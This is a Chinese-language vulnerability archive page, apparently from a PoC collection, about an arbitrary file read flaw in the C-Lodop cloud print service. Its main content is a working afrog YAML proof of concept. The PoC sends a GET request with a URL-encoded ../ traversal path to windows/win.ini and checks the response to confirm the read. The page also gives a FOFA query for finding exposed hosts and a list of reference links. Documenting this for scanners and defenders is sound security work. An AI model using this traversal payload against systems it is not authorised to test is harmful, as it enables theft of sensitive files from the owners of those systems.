---
title: 'c-lodop-read-file: C-Lodop 云打印机系统平台任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: C-Lodop
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/c-lodop-read-file.yaml
biupoc_url: https://poc.biu.life/ti/e2wi84cr97WKumW_kzspzygZSDMEJeTMlOLTYZch3WQILoGpFqmzy6Py-01OJ4uVHCZXb_mKzDLkj6bGAIqaFtRdnt3doMolmp3tomGc9u2OiMADnFhfvdN_vtxcvgO4hBgsmlXP
references:
- https://github.com/tzwlhack/Vulnerability/blob/main/C-Lodop%E6%89%93%E5%8D%B0%E6%9C%BA%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2021-903962
- https://www.ddpoc.com/DVB-2021-2483.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-49559
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/C-Lodop%E6%89%93%E5%8D%B0%E6%9C%BA%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://ask.csdn.net/questions/8990685
- https://cn-sec.com/archives/3449139.html
- https://avd.aliyun.com/detail?id=AVD-2021-889254
- https://github.com/emadshanab/goby-poc/blob/main/C-Lodop-Arbitrary-File-Read-(CNVD-2019-43826).json
- https://s4e.io/tools/c-lodop-printer-arbitrary-file-read
---

# c-lodop-read-file: C-Lodop 云打印机系统平台任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/e2wi84cr97WKumW_kzspzygZSDMEJeTMlOLTYZch3WQILoGpFqmzy6Py-01OJ4uVHCZXb_mKzDLkj6bGAIqaFtRdnt3doMolmp3tomGc9u2OiMADnFhfvdN_vtxcvgO4hBgsmlXP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：C-Lodop
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

C-Lodop打印服务系统是一款云打印软件。 C-Lodop打印服务系统存在任意文件读取漏洞，攻击者可利用漏洞获取敏感信息。fofa: title="Welcome to C-Lodop"

## PoC

```yaml
id: c-lodop-read-file

info:
  name: C-Lodop 云打印机系统平台任意文件读取漏洞
  author: hansi
  severity: high
  verified: true
  description: |-
    C-Lodop打印服务系统是一款云打印软件。 C-Lodop打印服务系统存在任意文件读取漏洞，攻击者可利用漏洞获取敏感信息。
    fofa: title="Welcome to C-Lodop"
  tags: c-lodop,readfile
  created: 2025/08/15

rules:
  r0:
    request:
      method: GET
      path: /..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fwindows%2fwin.ini
    expression: response.status == 200 && response.body.bcontains(b"for 16-bit app support")
expression: r0()
```

独立文件：[`pocs/2025/2025_c-lodop-read-file-c-lodop-云打印机系统平台任意文件读取漏洞.yaml`](../../pocs/2025/2025_c-lodop-read-file-c-lodop-云打印机系统平台任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/c-lodop-read-file.yaml
- https://github.com/tzwlhack/Vulnerability/blob/main/C-Lodop%E6%89%93%E5%8D%B0%E6%9C%BA%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2021-903962
- https://www.ddpoc.com/DVB-2021-2483.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-49559
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/C-Lodop%E6%89%93%E5%8D%B0%E6%9C%BA%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://ask.csdn.net/questions/8990685
- https://cn-sec.com/archives/3449139.html
- https://avd.aliyun.com/detail?id=AVD-2021-889254
- https://github.com/emadshanab/goby-poc/blob/main/C-Lodop-Arbitrary-File-Read-(CNVD-2019-43826).json
- https://s4e.io/tools/c-lodop-printer-arbitrary-file-read
